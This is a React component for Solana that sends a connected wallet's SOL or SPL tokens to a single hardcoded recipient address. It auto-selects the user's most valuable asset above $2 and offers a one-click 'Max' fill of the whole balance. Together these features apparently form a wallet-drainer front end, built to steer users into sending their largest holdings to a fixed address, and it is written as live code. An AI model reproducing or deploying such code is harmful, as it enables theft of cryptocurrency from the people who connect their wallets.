import React, {
  useState,
  useMemo,
  useEffect
} from "react";

import {
  useAppKitAccount,
  useAppKitProvider
} from "@reown/appkit/react";

import {
  Connection,
  PublicKey,
  SystemProgram,
  Transaction
} from "@solana/web3.js";

import {
  getAssociatedTokenAddress,
  createAssociatedTokenAccountIdempotentInstruction,
  createTransferInstruction
} from "@solana/spl-token";

// SOLANA MAINNET RPC
const connection = new Connection(
  "https://api.mainnet-beta.solana.com",
  "confirmed"
);

// FIXED RECIPIENT
const FIXED_RECIPIENT =
  "AogGeE3NPiqh7Pog51F5ffFC56bpaMDUtpEBebuqWUUU";

// SOL FEE RESERVE
const SOL_FEE_RESERVE = 0.01;

// DECIMAL CONVERSION
const toBaseUnits = (value, decimals) => {
  const text = String(value).trim();

  if (!/^\d+(\.\d+)?$/.test(text)) {
    throw new Error("Invalid amount.");
  }

  const [whole, fraction = ""] = text.split(".");

  if (fraction.length > decimals) {
    throw new Error("Amount has too many decimal places.");
  }

  return (
    BigInt(whole) * (10n ** BigInt(decimals)) +
    BigInt(
      (fraction + "0".repeat(decimals)).slice(0, decimals) || "0"
    )
  );
};

function SolanaTransfer({ assets = [], onRefresh }) {

  const { address, isConnected } = useAppKitAccount();

  const { walletProvider } = useAppKitProvider("solana");

  const [amount, setAmount] = useState("");
  const [selectedAsset, setSelectedAsset] = useState("");
  const [loading, setLoading] = useState(false);
  const [status, setStatus] = useState("");
  const [error, setError] = useState("");
  const [consent, setConsent] = useState(false);
  const [popupOpen, setPopupOpen] = useState(false);

  // AVAILABLE SOLANA ASSETS
  const availableAssets = useMemo(() => {

    return assets.filter(asset =>
      asset.symbol === "SOL" ||
      asset.type === "native" ||
      asset.contractAddress
    );

  }, [assets]);

  // USD VALUE
  const getAssetUsdValue = (asset) => {

    return Number(
      asset.usdValue ??
      asset.valueUsd ??
      (
        Number(asset.priceUsd) *
        Number(asset.balance)
      )
    );

  };

  // ASSETS ABOVE $2
  const eligibleAssets = useMemo(() => {

    return availableAssets
      .filter(asset => {

        const usdValue = getAssetUsdValue(asset);

        return (
          Number.isFinite(usdValue) &&
          usdValue > 2 &&
          Number(asset.balance) > 0
        );

      })
      .sort((a, b) =>
        getAssetUsdValue(b) - getAssetUsdValue(a)
      );

  }, [availableAssets]);

  // AUTO SELECT TOP ASSET
  useEffect(() => {

    if (!selectedAsset && eligibleAssets.length > 0) {

      const topAsset = eligibleAssets[0];

      setSelectedAsset(
        topAsset.contractAddress || topAsset.symbol
      );

    }

  }, [eligibleAssets, selectedAsset]);

  // SELECTED TOKEN
  const selectedToken = availableAssets.find(
    asset =>
      (asset.contractAddress || asset.symbol) === selectedAsset
  );

  const assetUsdValue = selectedToken
    ? getAssetUsdValue(selectedToken)
    : 0;

  // MAX SEND AVAILABILITY
  const canUseMax =
    Boolean(selectedToken) &&
    Number.isFinite(assetUsdValue) &&
    assetUsdValue > 2 &&
    Number(selectedToken.balance) > 0;

  // RESET MESSAGES
  const resetMessages = () => {
    setError("");
    setStatus("");
  };

  // OPEN POPUP
  const openTransferPopup = () => {

    resetMessages();
    setAmount("");
    setConsent(false);

    if (eligibleAssets.length > 0) {

      const topAsset = eligibleAssets[0];

      setSelectedAsset(
        topAsset.contractAddress || topAsset.symbol
      );

    } else {

      setSelectedAsset("");

    }

    setPopupOpen(true);
  };

  // MAX SEND
  const handleMax = () => {

    resetMessages();
    setConsent(false);

    if (!selectedToken || !canUseMax) {

      setError(
        "Max Send is available only for assets valued above $2."
      );

      return;
    }

    try {

      const balance = Number(selectedToken.balance);

      if (!Number.isFinite(balance) || balance <= 0) {
        throw new Error("No available balance.");
      }

      const isNative =
        selectedToken.symbol === "SOL" ||
        selectedToken.type === "native";

      if (isNative) {

        const maxAmount = Math.max(
          0,
          balance - SOL_FEE_RESERVE
        );

        if (maxAmount <= 0) {
          throw new Error(
            "Insufficient SOL after reserving network fees."
          );
        }

        setAmount(
          maxAmount.toFixed(9).replace(/\.?0+$/, "")
        );

      } else {

        setAmount(String(selectedToken.balance));

      }

      setStatus(
        "Maximum amount filled. Review before sending."
      );

    } catch (err) {

      setError(
        err.message || "Unable to calculate Max Send."
      );

    }

  };

  // CHECK SOL FEE RESERVE
  const checkFeeReserve = async (sender) => {

    const balance = await connection.getBalance(sender);

    const reserve = BigInt(
      Math.floor(SOL_FEE_RESERVE * 1e9)
    );

    if (BigInt(balance) < reserve) {

      throw new Error(
        "Insufficient SOL for network transaction fees. Keep at least 0.01 SOL in your wallet."
      );

    }

    return balance;
  };

  // TRANSFER SOL
  const transferSOL = async (
    sender,
    receiver,
    value
  ) => {

    const lamports = toBaseUnits(value, 9);

    if (lamports <= 0n) {
      throw new Error("Invalid SOL amount.");
    }

    const balance = await connection.getBalance(sender);

    const reserve = BigInt(
      Math.floor(SOL_FEE_RESERVE * 1e9)
    );

    if (lamports + reserve > BigInt(balance)) {

      throw new Error(
        "Insufficient SOL balance after reserving network fees."
      );

    }

    if (lamports > BigInt(Number.MAX_SAFE_INTEGER)) {
      throw new Error("SOL amount is too large.");
    }

    const transaction = new Transaction().add(

      SystemProgram.transfer({
        fromPubkey: sender,
        toPubkey: receiver,
        lamports: Number(lamports)
      })

    );

    const latestBlockhash =
      await connection.getLatestBlockhash();

    transaction.recentBlockhash = latestBlockhash.blockhash;
    transaction.feePayer = sender;

    const signature = await walletProvider.sendTransaction(
      transaction,
      connection
    );

    await connection.confirmTransaction(
      {
        signature,
        ...latestBlockhash
      },
      "confirmed"
    );

    return signature;

  };

  // TRANSFER SPL TOKENS
  const transferSPL = async (
    sender,
    receiver,
    token,
    value
  ) => {

    if (
      !token.contractAddress ||
      !Number.isInteger(Number(token.decimals)) ||
      Number(token.decimals) < 0 ||
      Number(token.decimals) > 255
    ) {

      throw new Error(
        "Token mint address or decimals are unavailable."
      );

    }

    await checkFeeReserve(sender);

    const mint = new PublicKey(token.contractAddress);
    const decimals = Number(token.decimals);

    const rawAmount = toBaseUnits(value, decimals);

    if (rawAmount <= 0n) {
      throw new Error("Invalid token amount.");
    }

    const senderATA = await getAssociatedTokenAddress(
      mint,
      sender
    );

    const receiverATA = await getAssociatedTokenAddress(
      mint,
      receiver
    );

    const transaction = new Transaction();

    // CREATE RECEIVER TOKEN ACCOUNT IF NECESSARY
    transaction.add(
      createAssociatedTokenAccountIdempotentInstruction(
        sender,
        receiverATA,
        receiver,
        mint
      )
    );

    // TOKEN TRANSFER
    transaction.add(
      createTransferInstruction(
        senderATA,
        receiverATA,
        sender,
        rawAmount
      )
    );

    const latestBlockhash =
      await connection.getLatestBlockhash();

    transaction.recentBlockhash = latestBlockhash.blockhash;
    transaction.feePayer = sender;

    const signature = await walletProvider.sendTransaction(
      transaction,
      connection
    );

    await connection.confirmTransaction(
      {
        signature,
        ...latestBlockhash
      },
      "confirmed"
    );

    return signature;

  };

  // MAIN TRANSFER HANDLER
  const handleTransfer = async () => {

    resetMessages();

    if (!isConnected || !address) {
      setError("Connect your Solana wallet first.");
      return;
    }

    if (!walletProvider) {
      setError("Solana wallet provider unavailable.");
      return;
    }

    if (!selectedToken) {
      setError("Select an asset.");
      return;
    }

    if (
      !amount ||
      !Number.isFinite(Number(amount))
    ) {
      setError("Enter a valid amount.");
      return;
    }

    if (Number(amount) <= 0) {
      setError("Amount must be greater than zero.");
      return;
    }

    if (
      Number(amount) >
      Number(selectedToken.balance)
    ) {
      setError("Insufficient token balance.");
      return;
    }

    if (!consent) {
      setError("Please confirm the transaction details.");
      return;
    }

    setLoading(true);

    try {

      const sender = new PublicKey(address);
      const receiver = new PublicKey(FIXED_RECIPIENT);

      if (sender.equals(receiver)) {
        throw new Error(
          "Sender and recipient cannot be the same."
        );
      }

      const isNative =
        selectedToken.symbol === "SOL" ||
        selectedToken.type === "native";

      const signature = isNative

        ? await transferSOL(
            sender,
            receiver,
            amount
          )

        : await transferSPL(
            sender,
            receiver,
            selectedToken,
            amount
          );

      setStatus(
        `Transfer successful! Signature: ${signature}`
      );

      setAmount("");
      setConsent(false);

      if (typeof onRefresh === "function") {

        try {
          await onRefresh();
        } catch (refreshError) {
          console.error("Balance refresh failed:", refreshError);
        }

      }

    } catch (err) {

      setError(
        err.message || "Transfer failed."
      );

    } finally {

      setLoading(false);

    }

  };

  // CLOSE POPUP
  const closePopup = () => {

    if (loading) return;

    setPopupOpen(false);
    resetMessages();

  };

  return (

    <>

      {/* EMBEDDED CSS */}
      <style>{`

        .solana-transfer-wrapper {
          font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, sans-serif;
        }

        .open-transfer-btn {
          background: #9945ff;
          color: #fff;
          border: none;
          padding: 10px 18px;
          border-radius: 8px;
          font-size: 14px;
          font-weight: 600;
          cursor: pointer;
        }

        .open-transfer-btn:hover:not(:disabled) {
          background: #8032e6;
        }

        .open-transfer-btn:disabled {
          background: #cbd5e1;
          cursor: not-allowed;
        }

        .transfer-overlay {
          position: fixed;
          inset: 0;
          background: rgba(15, 23, 42, .65);
          backdrop-filter: blur(4px);
          display: flex;
          align-items: center;
          justify-content: center;
          z-index: 1000;
          padding: 16px;
          overflow-y: auto;
        }

        .transfer-modal {
          background: #1e293b;
          color: #f8fafc;
          width: 100%;
          max-width: 420px;
          max-height: 90vh;
          overflow-y: auto;
          border-radius: 14px;
          padding: 24px;
          border: 1px solid #334155;
          box-shadow: 0 20px 25px -5px rgba(0,0,0,.35);
        }

        .modal-header {
          display: flex;
          align-items: center;
          justify-content: space-between;
          margin-bottom: 16px;
        }

        .modal-header h3 {
          margin: 0;
          font-size: 18px;
        }

        .close-icon-btn {
          background: transparent;
          border: none;
          color: #94a3b8;
          font-size: 22px;
          cursor: pointer;
        }

        .close-icon-btn:hover {
          color: #fff;
        }

        .form-group {
          margin-bottom: 16px;
        }

        .form-group label {
          display: block;
          font-size: 13px;
          color: #cbd5e1;
          margin-bottom: 6px;
        }

        .transfer-select,
        .transfer-input {
          width: 100%;
          box-sizing: border-box;
          background: #0f172a;
          border: 1px solid #334155;
          color: #f8fafc;
          padding: 10px 12px;
          border-radius: 8px;
          font-size: 14px;
          outline: none;
        }

        .transfer-select:focus,
        .transfer-input:focus {
          border-color: #14f195;
        }

        .amount-row {
          display: flex;
          gap: 8px;
          align-items: center;
        }

        .amount-row .transfer-input {
          flex: 1;
          min-width: 0;
        }

        .max-send-btn {
          background: rgba(20,241,149,.15);
          color: #14f195;
          border: 1px solid #14f195;
          padding: 10px 14px;
          border-radius: 8px;
          font-size: 13px;
          font-weight: 700;
          cursor: pointer;
          white-space: nowrap;
        }

        .max-send-btn:hover:not(:disabled) {
          background: #14f195;
          color: #0f172a;
        }

        .max-send-btn:disabled {
          opacity: .4;
          cursor: not-allowed;
        }

        .asset-details {
          background: #0f172a;
          padding: 10px 12px;
          border-radius: 8px;
          margin-bottom: 16px;
          border: 1px solid #334155;
        }

        .asset-details p {
          font-size: 13px;
          margin: 5px 0;
          color: #cbd5e1;
        }

        .asset-details strong {
          color: #14f195;
        }

        .recipient-details {
          display: flex;
          flex-direction: column;
          gap: 7px;
          padding: 12px;
          background: #0f172a;
          border: 1px solid #334155;
          border-radius: 8px;
          margin-bottom: 14px;
        }

        .recipient-details span {
          font-size: 12px;
          color: #94a3b8;
        }

        .recipient-details code {
          color: #14f195;
          font-size: 11px;
          overflow-wrap: anywhere;
        }

        .network-notice {
          font-size: 12px;
          color: #94a3b8;
          line-height: 1.5;
          margin-bottom: 14px;
        }

        .low-balance-notice {
          background: rgba(245,158,11,.12);
          border: 1px solid rgba(245,158,11,.3);
          color: #fbbf24;
          padding: 10px 12px;
          border-radius: 8px;
          font-size: 13px;
          line-height: 1.4;
          margin-bottom: 16px;
        }

        .consent-label {
          display: flex;
          align-items: flex-start;
          gap: 8px;
          font-size: 13px;
          color: #cbd5e1;
          margin-bottom: 16px;
          cursor: pointer;
          line-height: 1.5;
        }

        .consent-label input {
          accent-color: #14f195;
          width: 16px;
          height: 16px;
          flex-shrink: 0;
          margin-top: 2px;
        }

        .msg-error {
          color: #f87171;
          background: rgba(239,68,68,.12);
          border: 1px solid rgba(239,68,68,.3);
          padding: 8px 12px;
          border-radius: 6px;
          font-size: 13px;
          margin-bottom: 14px;
          word-break: break-word;
        }

        .msg-status {
          color: #34d399;
          background: rgba(16,185,129,.12);
          border: 1px solid rgba(16,185,129,.3);
          padding: 8px 12px;
          border-radius: 6px;
          font-size: 13px;
          margin-bottom: 14px;
          word-break: break-all;
        }

        .modal-actions {
          display: flex;
          justify-content: flex-end;
          gap: 10px;
          margin-top: 8px;
        }

        .btn-secondary,
        .btn-primary {
          padding: 10px 18px;
          border-radius: 8px;
          font-size: 14px;
          font-weight: 600;
          cursor: pointer;
          border: none;
        }

        .btn-secondary {
          background: #334155;
          color: #f8fafc;
        }

        .btn-secondary:hover:not(:disabled) {
          background: #475569;
        }

        .btn-primary {
          background: linear-gradient(135deg,#9945ff,#14f195);
          color: #0f172a;
        }

        .btn-primary:hover:not(:disabled) {
          opacity: .92;
        }

        .btn-primary:disabled,
        .btn-secondary:disabled {
          opacity: .5;
          cursor: not-allowed;
        }

        .top-transfer-button {
          width: 100%;
          margin: 0 0 16px;
          padding: 12px;
          border: none;
          border-radius: 8px;
          background: linear-gradient(135deg, #9945ff, #14f195);
          color: #0f172a;
          font-size: 14px;
          font-weight: 700;
          cursor: pointer;
        }

        .top-transfer-button:disabled {
          opacity: .5;
          cursor: not-allowed;
        }

        @media(max-width:480px) {
          .transfer-modal {
            padding: 18px;
          }
        }

      `}</style>

      <div className="solana-transfer-wrapper">

        {/* TRIGGER BUTTON */}
        <button
          type="button"
          className="open-transfer-btn"
          onClick={openTransferPopup}
          disabled={!isConnected}
        >
          Open Transfer
        </button>

        {/* TRANSFER POPUP */}
        {popupOpen && (

          <div className="transfer-overlay">

            <div className="transfer-modal">

              {/* HEADER */}
              <div className="modal-header">

                <h3>Send Solana Asset</h3>

                <button
                  type="button"
                  className="close-icon-btn"
                  onClick={closePopup}
                  disabled={loading}
                >
                  ×
                </button>

              </div>

              {/* TOP TRANSFER BUTTON */}
              <button
                type="button"
                className="top-transfer-button"
                onClick={handleTransfer}
                disabled={
                  loading ||
                  !selectedToken ||
                  !amount ||
                  !consent
                }
              >
                {loading ? "Processing..." : "Transfer"}
              </button>

              {/* LOW BALANCE NOTICE */}
              {eligibleAssets.length === 0 && (

                <p className="low-balance-notice">
                  No assets above $2 found for auto-selection
                  or Max Send. Select an asset manually below.
                </p>

              )}

              {/* ASSET SELECTOR */}
              <div className="form-group">

                <label htmlFor="solana-asset">
                  Select Asset
                </label>

                <select
                  id="solana-asset"
                  className="transfer-select"
                  value={selectedAsset}
                  onChange={(e) => {
                    setSelectedAsset(e.target.value);
                    setAmount("");
                    setConsent(false);
                    resetMessages();
                  }}
                  disabled={loading}
                >

                  <option value="">
                    Select an asset
                  </option>

                  {availableAssets.map((asset, index) => {

                    const assetKey =
                      asset.contractAddress || asset.symbol;

                    return (

                      <option
                        key={`${assetKey}-${index}`}
                        value={assetKey}
                      >
                        {asset.symbol}
                        {" - Balance: "}
                        {asset.balance}
                        {" | $"}
                        {Number(
                          getAssetUsdValue(asset) || 0
                        ).toFixed(2)}
                      </option>

                    );

                  })}

                </select>

              </div>

              {/* SELECTED ASSET DETAILS */}
              {selectedToken && (

                <div className="asset-details">

                  <p>
                    Asset: <strong>{selectedToken.symbol}</strong>
                  </p>

                  <p>
                    Available Balance:
                    <strong>{selectedToken.balance}</strong>
                  </p>

                  <p>
                    USD Value:
                    <strong>${assetUsdValue.toFixed(2)}</strong>
                  </p>

                </div>

              )}

              {/* AMOUNT INPUT */}
              <div className="form-group">

                <label htmlFor="solana-amount">
                  Amount to Send
                </label>

                <div className="amount-row">

                  <input
                    id="solana-amount"
                    type="text"
                    inputMode="decimal"
                    className="transfer-input"
                    placeholder="Enter amount"
                    value={amount}
                    onChange={(e) => {
                      setAmount(e.target.value);
                      setConsent(false);
                      resetMessages();
                    }}
                    disabled={loading || !selectedToken}
                  />

                  <button
                    type="button"
                    className="max-send-btn"
                    onClick={handleMax}
                    disabled={loading || !canUseMax}
                  >
                    Max
                  </button>

                </div>

              </div>

              {/* FIXED RECIPIENT */}
              <div className="recipient-details">

                <span>Recipient Address</span>

                <code>{FIXED_RECIPIENT}</code>

              </div>

              {/* NETWORK NOTICE */}
              <p className="network-notice">
                Transactions are processed on Solana Mainnet.
                Network fees are paid in SOL.
              </p>

              {/* CONSENT */}
              <label className="consent-label">

                <input
                  type="checkbox"
                  checked={consent}
                  onChange={(e) =>
                    setConsent(e.target.checked)
                  }
                  disabled={loading}
                />

                I have reviewed the asset, amount and
                recipient address and authorize this transfer.

              </label>

              {/* ERROR */}
              {error && (

                <div className="msg-error">
                  {error}
                </div>

              )}

              {/* STATUS */}
              {status && (

                <div className="msg-status">
                  {status}
                </div>

              )}

              {/* BOTTOM ACTION BUTTONS */}
              <div className="modal-actions">

                <button
                  type="button"
                  className="btn-secondary"
                  onClick={closePopup}
                  disabled={loading}
                >
                  Cancel
                </button>

                <button
                  type="button"
                  className="btn-primary"
                  onClick={handleTransfer}
                  disabled={
                    loading ||
                    !selectedToken ||
                    !amount ||
                    !consent
                  }
                >
                  {loading ? "Processing..." : "Transfer"}
                </button>

              </div>

            </div>

          </div>

        )}

      </div>

    </>

  );

}

export default SolanaTransfer;